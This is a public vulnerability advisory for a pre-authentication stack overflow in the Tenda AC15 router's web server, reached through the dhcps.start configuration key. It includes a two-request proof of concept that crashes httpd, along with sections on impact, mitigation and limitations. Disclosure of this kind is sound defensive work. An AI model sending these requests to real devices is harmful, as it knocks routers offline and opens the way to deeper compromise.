# Tenda AC15 — Pre-Authentication Stack Buffer Overflow in `formGetDhcpServer` (`dhcps.start`)

| Field | Value |
|---|---|
| **Product** | Tenda AC15 (AC1900 wireless router) |
| **Firmware** | V15.03.05.19 |
| **Platform** | ARM32 little-endian, uClibc |
| **Vulnerability class** | CWE-121 — Stack-based Buffer Overflow |
| **Related weakness** | CWE-306 — Missing Authentication for Critical Function |
| **CVSS v3.1** | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` = **8.1 (High)** |
| **Authentication required** | None |
| **Attack vector** | Adjacent network (HTTP management interface) |
| **Impact** | Stack corruption in the root httpd; saved return address reachable; denial of service confirmed |
| **Status** | Confirmed in fixture (vendor httpd; libCfm GetValue stubbed to the analysed behaviour) |
| **CVE ID** | *Submitted — VulDB entry (2026-12-17)* |
| **Disclosure** | Public advisory (this repository) |

> **Fixture note.** No `cfmd` in the chroot; `GetValue` is a shim reimplementing the
> analysed original (`libCfm.so` → `strcpy(dest, value)`), with the value injected as
> `setcfm` would have written it.
>
> **Cross-model note.** Same handler family as CVE21 (AC18) / CVE31 (AC6); the AC15
> build was reproduced separately (handler `formGetDhcpServer` at `0x886b4`).

---

## 0. Repository layout

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `poc/getdhcpserver_overflow.py` | Sends the pre-auth write and getter requests |
| `evidence/transcript.txt` | Control / trigger status and crash |

---

## 1. Summary

`formGetDhcpServer` (`0x886b4`) reads `dhcps.start` into a stack buffer through
`GetValue`. The vendor `libCfm.so` `GetValue` performs an unbounded `strcpy`; a
600-byte value kills httpd with `SIGSEGV si_addr=0x41414140`. No stack canary.

## 2. Affected components

| Item | Value |
|---|---|
| Handler | `formGetDhcpServer` (`0x886b4`) |
| Sink | `libCfm.so GetValue` → `strcpy` |
| Key | `dhcps.start` |

## 3. Proof of concept

```
GET /goform/setcfm/x.jpg?name0=dhcps.start&value0=<600 bytes>&save=1
GET /goform/GetDhcpServer/x.jpg
```

- Control: `"0"` → `200`, httpd alive.
- Trigger: 600 × `"A"` → `200` then httpd dies with `SIGSEGV si_addr=0x41414140`.

## 4. Impact

- Unauthenticated stack corruption in the root web server.
- Saved return address reachable; DoS confirmed.
- No ROP / code execution constructed.

## 5. Mitigation

- Restrict management to a trusted LAN.
- Vendor fix pending: bound `GetValue`, cap `dhcps.start`, require auth for
  `setcfm`/`GetDhcpServer`.

## 6. Evidence and limitations

- Dynamic: vendor httpd under qemu-arm-static; crash `0x41414140`.
- `setcfm` → `cfmd` path stubbed; value injected through the GetValue shim.
- Not exercised: physical device, WAN, PC control beyond the crash.

## 7. Timeline

- 2026-12-17 — reproduced; advisory prepared and submitted.

## 8. Credit

Liu Puzhennan (@qwq-nm), Chen Hui.

## 9. License

MIT — see `LICENSE`.
